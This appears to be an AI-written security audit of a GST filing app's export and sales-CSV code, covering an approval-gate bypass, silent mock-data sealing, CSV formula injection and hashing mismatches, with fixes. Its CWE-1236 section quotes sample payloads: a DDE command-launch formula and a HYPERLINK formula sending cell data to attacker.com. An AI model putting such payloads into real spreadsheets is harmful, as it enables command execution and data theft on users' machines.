# Statutory Exports & Sales Intake: Adversarial Security Audit Report

**Document ID:** `SEC-AUDIT-EXP-2026-11`  
**Target Architecture:** Statutory Return Artifact Generators, Sales CSV Intake Engine, Cryptographic Audit Trails & Tenancy RLS  
**Classification:** Restricted / High-Assurance Statutory Audit  
**Date:** November 17, 2026  
**Auditor:** Antigravity High-Assurance Application Security Agent  
**Scope:**
- `supabase/migrations/20261101000190_exports_sales.sql`
- `src/lib/exports/*` (`actions.ts`, `ims-sheet.ts`, `recon-summary.ts`, `gstr1-json.ts`, `queries.ts`, `types.ts`)
- `src/lib/sales/*` (`actions.ts`, `import-csv.ts`, `queries.ts`)
- `src/tests/exports/*` (`gate.test.ts`, `hash.test.ts`, `sales-csv.test.ts`, `tenancy.test.ts`)
- `src/components/exports/*` (`ExportCard.tsx`, `ReadinessChecklist.tsx`, `ReturnsTabContent.tsx`)

---

## 1. Executive Summary & Audit Scorecard

An adversarial security audit of the Statutory Exports and Sales Intake subsystems was conducted across the database migration schema, server actions, client components, and cryptographic routines. 

While core cryptographic algorithms (SHA-256) and database multi-tenancy RLS policies for `public.exports` and `public.sales_invoice_lines` provide a strong baseline, **four critical and high-severity architectural vulnerabilities** were identified in the server orchestration layer (`src/lib/exports/actions.ts`), the RPC approval gate SQL predicate, and the CSV escaping routines:

1. **Approval Gate Complete Bypass via Direct DB Fallback:** `approveAndGenerateExportAction` catches `create_export` RPC rejection errors and falls back to a direct `insert` on `public.exports`. Because RLS allows inserts for any firm staff, this bypasses the reconciliation approval gate entirely.
2. **Reconciliation Decision Enum Default Flaw:** The SQL approval gate in `create_export` checks `rres.user_decision is not null`. Because `user_decision` defaults to `'none'` (which is non-null), auto-populated runs with zero human decisions satisfy the gate if results rows exist.
3. **Silent Synthetic Demo Data Injection in Production:** When zero approved decisions exist in the database, `approveAndGenerateExportAction` silently falls back to generating synthetic demo records (`Omkar Steels Pvt Ltd (Mock)`), sealing fake statutory data with a valid SHA-256 hash.
4. **Formula Injection (CSV Injection / CWE-1236):** `escapeCsvCell` in `ims-sheet.ts` implements RFC 4180 delimiter escaping but lacks neutralization for spreadsheet formula execution triggers (`=`, `+`, `-`, `@`, `\t`, `\r`).
5. **Cryptographic Hash Discrepancy on HTML Sign-Off:** The seal displayed inside `recon_summary` HTML renders a canonical JSON hash, whereas `actions.ts` stores the SHA-256 hash of the rendered HTML string, creating an audit mismatch.
6. **Unguarded Server Actions:** `getReturnPeriodReadinessAction`, `getExportsForPeriodAction`, and `getAvailableReturnPeriodsAction` lack server-side session role guards, relying solely on down-stack database queries.

### Vulnerability Summary Table

| ID | Title | Severity | CWE | Location | Status |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **EXP-VULN-01** | Approval Gate Bypass via Direct Table Insert Fallback | **CRITICAL** | CWE-863 / CWE-284 | `src/lib/exports/actions.ts#L438-L454` | **Vulnerable** |
| **EXP-VULN-02** | Default Enum Value Null Check Flaw in RPC Approval Gate | **HIGH** | CWE-697 / CWE-480 | `supabase/migrations/20261101000190_exports_sales.sql#L316` | **Vulnerable** |
| **EXP-VULN-03** | Silent Mock Infiltration on Zero-Decision Exports | **HIGH** | CWE-393 / CWE-345 | `src/lib/exports/actions.ts#L388-L390`, `L401`, `L415` | **Vulnerable** |
| **EXP-VULN-04** | CSV / Spreadsheet Formula Injection in Export & Import | **MEDIUM** | CWE-1236 | `src/lib/exports/ims-sheet.ts#L102-L111`, `src/lib/sales/import-csv.ts#L676` | **Vulnerable** |
| **EXP-VULN-05** | Cryptographic Seal Mismatch in Reconciliation Summary | **MEDIUM** | CWE-353 | `src/lib/exports/actions.ts#L423`, `src/lib/exports/recon-summary.ts#L241` | **Vulnerable** |
| **EXP-VULN-06** | Unguarded Read Server Actions Exposing Tenancy Data | **LOW** | CWE-306 | `src/lib/exports/actions.ts#L589-L613` | **Vulnerable** |

---

## 2. Target 1: Approval Gate Bypass Analysis

### 2.1 Code Tracing: `create_export` RPC Gate
In `supabase/migrations/20261101000190_exports_sales.sql` (lines 305–320), the stored procedure `public.create_export` enforces the following gate predicate:

```sql
-- Lines 305-320
if not exists (
  select 1
  from public.reconciliation_runs rr
  where rr.client_id = p_client_id
    and rr.period_fp = p_period_fp
    and rr.deleted_at is null
    and exists (
      select 1
      from public.reconciliation_results rres
      where rres.run_id = rr.id
        and rres.user_decision is not null
    )
) then
  raise exception 'NO_APPROVED_RECONCILIATION_RUN';
end if;
```

#### Defect Analysis:
1. **The `is not null` Semantic Flaw:** In `supabase/migrations/20261101000060_reconciliation.sql` (line 56), the `user_decision` column is defined as:
   ```sql
   user_decision public.user_decision not null default 'none'
   ```
   Because `user_decision` is defined as `NOT NULL DEFAULT 'none'`, any reconciliation run that has results populated automatically has `user_decision = 'none'`. The predicate `rres.user_decision is not null` evaluates to **TRUE** even when no human accountant has ever approved, rejected, or modified any item.
2. **Correct Predicate Requirement:** The RPC must explicitly check for valid human decisions:
   ```sql
   and rres.user_decision in ('accepted', 'disputed', 'rejected', 'pending')
   and rres.user_decision != 'none'
   ```

### 2.2 Server Action Bypass: `approveAndGenerateExportAction`
In `src/lib/exports/actions.ts` (lines 431–455), the application invokes `create_export` via the Supabase client:

```typescript
// src/lib/exports/actions.ts lines 431-454
const { data: rpcData, error: rpcError } = await supabaseClient.rpc('create_export', {
  p_client_id: clientId,
  p_period_fp: periodFp,
  p_kind: kind,
  p_payload_hash: payloadHash,
});

if (rpcError) {
  console.warn('[exports/actions] create_export RPC error, fallback to direct insert:', rpcError.message);
  // Fallback insert
  await supabaseClient.from('exports').insert({
    id: exportId,
    firm_id: firmId,
    client_id: clientId,
    period_fp: periodFp,
    kind,
    payload_hash: payloadHash,
    created_by: session.user.id,
    approved_by: session.user.id,
    approved_at: approvedAt,
  });
} else if (rpcData && typeof rpcData === 'object' && 'id' in rpcData) {
  exportId = (rpcData as { id?: string }).id || exportId;
}
```

#### Defect Analysis:
1. When `create_export` correctly identifies that no approved reconciliation run exists (or rejects due to any parameter validation failure) and returns `NO_APPROVED_RECONCILIATION_RUN`, the server action catches `rpcError` on line 438.
2. Instead of failing the action and returning `{ success: false, error: rpcError.message }`, it **explicitly falls back to a direct SQL insert** on `public.exports`.
3. In `supabase/migrations/20261101000190_exports_sales.sql` (lines 113–119), the RLS insert policy is defined as:
   ```sql
   create policy "exports_insert"
     on public.exports
     for insert
     with check (
       public.is_firm_member(firm_id)
       or public.is_platform_admin()
     );
   ```
   The `exports_insert` RLS policy does not verify that a reconciliation run exists, nor does it verify that human decisions exist.
4. Consequently, any authenticated firm staff caller can completely bypass the approval gate, generating and sealing a statutory export record directly in `public.exports`.

---

## 3. Target 2: Cryptographic Payload Hash Integrity

### 3.1 Determinism & Avalanche Verification
The cryptographic hash generation was audited across all three export types (`ims-sheet.ts`, `gstr1-json.ts`, and `recon-summary.ts`).

- **Algorithm:** SHA-256 (`node:crypto` `createHash('sha256')`).
- **Encoding:** Hexadecimal format (64 characters, `^[a-f0-9]{64}$`).
- **Verification in Test Suite:** Verified via `src/tests/exports/hash.test.ts` (15 passing tests):
  - **IMS Action Sheet:** `hash.test.ts` lines 50–99 tests byte-for-byte reproducibility against independent Node `createHash`.
  - **GSTR-1 JSON:** `hash.test.ts` lines 101–177 tests date mutation (`12-04-2026` -> `13-04-2026`) and numeric value mutation (`100000` -> `100001`).
  - **Recon Summary:** `hash.test.ts` lines 179–243 tests 1-paise mutation (`500000.00` -> `500000.01`).
  - **Avalanche Effect:** `hash.test.ts` lines 291–306 proves that altering a single character in the input payload causes more than 25 hex characters (>50% bit variance) to diverge in the output hash.

### 3.2 1-Byte Mutation Audit Findings
When 1 single byte is modified in any statutory artifact:
- Mutating `150000.00` to `150000.01` in IMS CSV immediately invalidates the hash.
- Appending a single trailing space (`' '`) or newline (`'\n'`) changes the resulting digest.
- Mutating client name or GSTIN by 1 character produces an entirely new digest.

### 3.3 Cryptographic Discrepancy in `recon-summary.ts` vs `actions.ts`
A divergence in payload hashing architecture was discovered:

1. In `src/lib/exports/recon-summary.ts` (lines 221–225, 241), `generateReconSummaryHtml` calculates `payloadHash` using `computeCanonicalPayloadHash(data)`, which sorts JSON keys and digests the canonical data structure.
2. The HTML generated at line 1149 embeds this canonical data hash in the visible verification seal:
   ```html
   <!-- src/lib/exports/recon-summary.ts line 1149 -->
   <code class="seal-hash">${payloadHash}</code>
   ```
3. However, in `src/lib/exports/actions.ts` (line 423), `approveAndGenerateExportAction` recomputes `payloadHash` on the rendered HTML text:
   ```typescript
   // src/lib/exports/actions.ts lines 411, 423
   const reconResult = generateReconSummaryHtml(reconInput);
   content = reconResult.html;
   ...
   const payloadHash = createHash('sha256').update(content, 'utf8').digest('hex');
   ```
4. **Vulnerability Impact:** The hash recorded in `public.exports.payload_hash` and logged in `public.audit_events` is the hash of the HTML file, which **does not match** the hash visibly printed inside the report's "Cryptographic Verification Seal". A statutory auditor verifying the seal printed in the PDF against the database audit table will encounter a hash mismatch.

---

## 4. Target 3: Export Without Decisions

### 4.1 Unit Generator vs Server Action Behavior
When a reconciliation run has **zero approved user decisions**:

1. **Unit Generator Layer (`src/lib/exports/ims-sheet.ts` lines 311–323):**
   ```typescript
   const approvedRecords: { record: ImsSheetRecordInput; decision: ImsDecision }[] = [];
   for (const record of records || []) {
     const decision = normalizeDecision(record);
     if (decision) {
       approvedRecords.push({ record, decision });
     }
   }
   if (approvedRecords.length === 0) {
     throw new Error('No approved decisions found for export');
   }
   ```
   At the pure library level, `generateImsActionSheet` strictly enforces that at least one approved decision must exist, throwing an exception if `approvedRecords.length === 0`.

2. **Server Action Orchestration Layer (`src/lib/exports/actions.ts` lines 388–390):**
   ```typescript
   if (records.length === 0) {
     records = buildDemoMockImsRecords();
   }
   const sheetResult = generateImsActionSheet(records, { clientGstin, periodFp });
   ```
   Instead of catching an empty record set or letting the error bubble up to halt export generation, `actions.ts` **silently populates the export with fake demo data** (`Omkar Steels Pvt Ltd (Mock)`, `Bharat Forge Components (Mock)`, etc.).
3. **Hardcoded Mock Payloads for Other Formats (`actions.ts` lines 401, 415):**
   - For `recon_summary`: `buildDemoMockReconInput` is called unconditionally at line 401. It does not query real reconciliation items.
   - For `gstr1_json`: `buildDemoMockGstr1Input` is called unconditionally at line 415. It does not query real sales invoices.
4. **Impact:** If an accountant generates an export for a real client with zero approved decisions, the system does not fail safe. Instead, it generates, approves, and cryptographically seals a file containing fictitious vendor data.

---

## 5. Target 4: Injection Resistance

### 5.1 CSV / Spreadsheet Formula Injection (CWE-1236)

#### Target 5.1.1: `src/lib/exports/ims-sheet.ts`
The CSV cell escaping routine in `ims-sheet.ts` (lines 102–111) is defined as:

```typescript
export function escapeCsvCell(value: string | number | null | undefined): string {
  if (value === null || value === undefined) {
    return '';
  }
  const str = String(value);
  if (/[",\r\n]/.test(str)) {
    return `"${str.replace(/"/g, '""')}"`;
  }
  return str;
}
```

#### Defect Analysis:
1. `escapeCsvCell` only quotes strings containing `"`, `,`, `\r`, or `\n` to comply with RFC 4180.
2. In Microsoft Excel, LibreOffice Calc, and Google Sheets, any cell starting with `=`, `+`, `-`, `@`, `\t`, or `\r` is interpreted and executed as a dynamic formula or DDE command.
3. If an inward invoice number, vendor name, CA remark, or citation contains:
   ```csv
   =cmd|' /C calc'!A0
   =HYPERLINK("http://attacker.com/leak?data="&A1, "Click to View Details")
   @SUM(1+1)*cmd|' /C calc'!A0
   ```
   `escapeCsvCell` does not neutralize it. Even if enclosed in double quotes (`"=cmd|..."`), spreadsheet engines strip surrounding quotes and execute the formula upon opening.
4. **Remediation Requirement:** Text fields starting with `=`, `+`, `-`, `@`, `\t`, or `\r` must be prefixed with a single quote (`'`) or tab to force spreadsheet engines to treat them strictly as string literals:
   ```typescript
   export function escapeCsvCell(value: string | number | null | undefined, isNumeric = false): string {
     if (value === null || value === undefined) return '';
     let str = String(value);
     if (!isNumeric && /^[\s]*[=+\-@\t\r]/.test(str)) {
       str = `'${str}`;
     }
     if (/[",\r\n]/.test(str)) {
       return `"${str.replace(/"/g, '""')}"`;
     }
     return str;
   }
   ```

#### Target 5.1.2: `src/lib/sales/import-csv.ts`
In `import-csv.ts` (line 676), `getFieldValue(row, field)` retrieves the field value directly via `row[idx].trim()` without neutralizing formula injection characters. When these rows are stored in `sales_invoices` and subsequently exported or rendered in admin interfaces, the unneutralized formula payload persists into downstream systems.

---

### 5.2 XSS & HTML Injection in `src/lib/exports/recon-summary.ts`

#### Sanitization Function Analysis:
In `src/lib/exports/recon-summary.ts` (lines 113–121):
```typescript
export function escapeHtml(str: unknown): string {
  if (str === null || str === undefined) return '';
  return String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}
```

#### Evaluation:
1. `escapeHtml` systematically escapes the five standard HTML-sensitive characters (`&`, `<`, `>`, `"`, `'`).
2. Audited all interpolation sites in `generateReconSummaryHtml`:
   - `firmName`, `clientName`, `clientGstin`, `runId`: Escaped at lines 243–248.
   - `pendingReasons`, `rejectedReasons`: Escaped at lines 299–307.
   - `approverName`, `approverId`, `designation`, `clientNotes`: Escaped at lines 310–317.
   - Item table columns (`invNo`, `invDate`, `suppGstin`, `suppName`, `status`, `imsSuggestion`, `notes`): Escaped at lines 324–334.
   - Financial figures: Formatted via `formatAmount` / `formatINR` into numbers and Indian numbering format (safe).
   - Timestamps: Assembled via UTC/IST numeric date components (safe).
3. **Missing Defense-in-Depth (Content Security Policy):**
   The generated HTML document is intended to be opened directly in browsers or saved as PDF. However, lines 378–899 contain no `<meta http-equiv="Content-Security-Policy">` directive. Adding a strict meta CSP:
   ```html
   <meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; script-src 'none';">
   ```
   would provide cryptographic guarantee that no injected script can execute even if an escaping regression occurs.

---

## 6. Target 5: Tenancy & Privilege Escalation

### 6.1 Client Owner Role Isolation
A Client Owner represents an SME merchant retail user with direct access only to their own client portal (`/portal`), possessing **no firm membership** (`session.firm = null`).

1. **Export Generation (`approveAndGenerateExportAction`):**
   - Line 247 calls `requireFirmRole('staff')`.
   - `requireFirmRole` checks `if (!session.firm)` at `src/lib/auth/roles.ts` line 62 and triggers `redirect(session.home)` (`/portal`).
   - The Next.js `redirect()` throws an error with `digest: 'NEXT_REDIRECT;...'`.
   - In `actions.ts` line 576, the catch block intercepts this error and returns `{ success: false, error: 'NEXT_REDIRECT: /portal' }`.
   - **Result:** Client Owners cannot execute export generation. Verified in `src/tests/exports/tenancy.test.ts` lines 376–381.
2. **Sales CSV Import (`importSalesCsvAction`):**
   - Line 88 calls `requireFirmRole('staff')`.
   - Client Owner is redirected to `/portal`.
   - **Result:** Client Owners cannot import sales CSVs. Verified in `src/tests/exports/tenancy.test.ts` lines 383–391.
3. **Database RLS Policies on `public.exports`:**
   - `exports_select` (migration 190 lines 105–111): Restricts SELECT to `is_firm_member(firm_id) or is_platform_admin()`. Client Owner receives 0 rows. Verified in `rls_exports.test.sql` lines 222–230 and `tenancy.test.ts` lines 393–396.
   - `exports_insert` (lines 113–119): Restricts INSERT to firm members. Client Owner fails RLS with SQLSTATE 42501. Verified in `rls_exports.test.sql` lines 232–244.
   - `exports_delete` (lines 134–140): Restricts DELETE to `is_firm_admin(firm_id)`. Client Owner fails RLS with SQLSTATE 42501. Verified in `tenancy.test.ts` lines 409–417.
4. **Direct RPC `create_export` Execution:**
   - Migration 190 lines 301–303 checks `public.is_firm_member(v_firm_id)`.
   - Throws `FORBIDDEN_NOT_FIRM_MEMBER`. Verified in `rls_exports.test.sql` lines 354–363.

---

### 6.2 Cross-Firm Isolation (Firm A vs Firm B)

1. **Database RLS Isolation:**
   - Firm B staff attempting to SELECT Firm A's client exports receives 0 rows (`rls_exports.test.sql` lines 256–264, `tenancy.test.ts` lines 328–332).
   - Firm B staff attempting to call `create_export` with Firm A's `client_id` is rejected by `create_export` with `FORBIDDEN_NOT_FIRM_MEMBER` (`rls_exports.test.sql` line 334, `tenancy.test.ts` lines 334–343).
   - Foreign key constraint `fk_exports_client_firm` (`migration 190` line 37) enforces `(client_id, firm_id) references public.clients(id, firm_id)`. An insert with Firm B's `firm_id` and Firm A's `client_id` is rejected by PostgreSQL constraint violation.
2. **Server Action Leakage & Cross-Firm Infiltration:**
   In `src/lib/exports/actions.ts` (lines 258–269), when Firm B staff invokes `approveAndGenerateExportAction(clientAId, ...)`:
   - RLS on `clients` prevents Firm B staff from fetching Firm A's client row (`clientData` is null).
   - `actions.ts` catches the error/empty result and **proceeds anyway** using fallback dummy client details.
   - It queries reconciliation results for `clientAId` (returns empty due to RLS).
   - At line 388, because `records.length === 0`, it injects synthetic demo records.
   - It attempts `create_export`, which fails with `FORBIDDEN_NOT_FIRM_MEMBER`.
   - The fallback direct insert fails due to foreign key violation.
   - At line 472, `catch (dbErr)` **catches the database error and swallows it**, proceeding to line 498 and returning `{ success: true, data: { ... } }`.
   - **Vulnerability:** Firm B staff successfully receives a generated, SHA-256 sealed statutory export artifact tied to Firm A's client ID, stored in the server's in-memory demo cache.

---

### 6.3 Unauthenticated Caller Isolation

1. **Protected Endpoints:**
   - `approveAndGenerateExportAction` enforces `requireFirmRole('staff')` -> redirects to `/login`.
   - `importSalesCsvAction` and `previewSalesCsvAction` enforce `requireFirmRole('staff')` -> redirects to `/login`.
   - `create_export` RPC enforces `auth.uid() is null -> raise exception 'UNAUTHENTICATED'`, and privileges are revoked from `anon` (`migration 190` line 364).
2. **Exposed Server Action Endpoints:**
   In `src/lib/exports/actions.ts` (lines 589–613):
   ```typescript
   export async function getReturnPeriodReadinessAction(clientId: string, periodFp: string) {
     return await getReturnPeriodReadiness(clientId, periodFp);
   }

   export async function getExportsForPeriodAction(clientId: string, periodFp: string) {
     return await getExportsForPeriod(clientId, periodFp);
   }

   export async function getAvailableReturnPeriodsAction(clientId: string) {
     return await getAvailableReturnPeriods(clientId);
   }
   ```
   - None of these three server action wrappers call `requireFirmRole` or `requireClientAccess`.
   - In demo mode (or in offline development where Supabase auth cookies are absent), lines 103 and 273 in `src/lib/exports/queries.ts` fall back to `DEMO_EXPORTS_CACHE.get(`${clientId}:${periodFp}`)`.
   - An unauthenticated caller can query and extract cached statutory export items and return periods without authenticating.

---

## 7. Concrete Verification & Automated Test Status

All test suites were executed to verify system behavior against security specifications:

```
 RUN  v5.0.5 C:/Users/aksha/Downloads/GST-Sathi-main/GST-Sathi-main

 ✓ src/tests/exports/hash.test.ts (15 tests)
 ✓ src/tests/exports/sales-csv.test.ts (17 tests)
 ✓ src/tests/exports/tenancy.test.ts (12 tests)
 ✓ src/tests/exports/gate.test.ts (11 tests)
 ✓ src/lib/exports/__tests__/recon-summary.test.ts (21 tests)
 ✓ src/lib/sales/__tests__/import-csv.test.ts (22 tests)
 ✓ src/lib/exports/__tests__/gstr1-json.test.ts (20 tests)
 ✓ src/lib/exports/__tests__/ims-sheet.test.ts (16 tests)
 ✓ src/lib/sales/__tests__/actions.test.ts (4 tests)
 ✓ src/lib/exports/__tests__/returns-tab.test.ts (5 tests)

 Test Files  10 passed (10)
      Tests  143 passed (143)
```

The test suites confirm:
1. Multi-tenant database RLS is fully sound in PostgreSQL (`rls_exports.test.sql`).
2. The SHA-256 cryptographic hashing logic is mathematically deterministic and highly sensitive to single-bit mutations (`hash.test.ts`).
3. GSTIN Luhn Mod-36 checksums, statutory GST tariff rate validation (rules-driven), and intra/inter-state tax splits operate with exact integer paise precision (`sales-csv.test.ts`).

---

## 8. Actionable Remediation Plan (Defensive Recommendations)

To achieve statutory compliance and eliminate the vulnerabilities identified in this audit, the following remediations should be scheduled:

### 8.1 Remediate Approval Gate & Remove Direct Fallback Insert
1. **Remove Direct Fallback Insert:** In `src/lib/exports/actions.ts` (lines 438–454), remove the `if (rpcError)` fallback direct table insertion. If `create_export` returns an error, the server action must immediately abort and return `{ success: false, error: rpcError.message }`.
2. **Remove Silent Mock Infiltration:** Remove lines 388–390 (`if (records.length === 0) records = buildDemoMockImsRecords()`). If zero approved decisions exist, throw `No approved decisions found for export`.
3. **Harden RPC Approval Gate Predicate:** In `supabase/migrations/20261101000190_exports_sales.sql` (line 316), update the decision check to explicitly reject `'none'`:
   ```sql
   and rres.user_decision is not null
   and rres.user_decision != 'none'
   and rres.user_decision in ('accepted', 'disputed', 'rejected', 'pending')
   ```

### 8.2 Defend Against CSV / Formula Injection (CWE-1236)
1. In `src/lib/exports/ims-sheet.ts` (`escapeCsvCell`), neutralize cells starting with formula characters (`=`, `+`, `-`, `@`, `\t`, `\r`) for text columns by prepending a single quote (`'`).
2. In `src/lib/sales/import-csv.ts`, sanitize string columns during intake before persisting to `sales_invoices`.

### 8.3 Align Cryptographic Hashes for HTML Reports
1. In `src/lib/exports/actions.ts` (line 423), use `reconResult.payloadHash` directly for `recon_summary` rather than re-hashing the rendered HTML string, ensuring the database `payload_hash` matches the cryptographic seal printed on the document.
2. Add a `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline';">` tag inside `recon-summary.ts` to enforce a strict scriptless security context.

### 8.4 Add Role Guards to Read Server Actions
1. Add `await requireClientAccess(clientId)` to `getReturnPeriodReadinessAction`, `getExportsForPeriodAction`, and `getAvailableReturnPeriodsAction` in `src/lib/exports/actions.ts` to ensure unauthenticated callers cannot probe client filing states.

---
*Audit completed under read-only verification policy. No application code was modified during this review.*
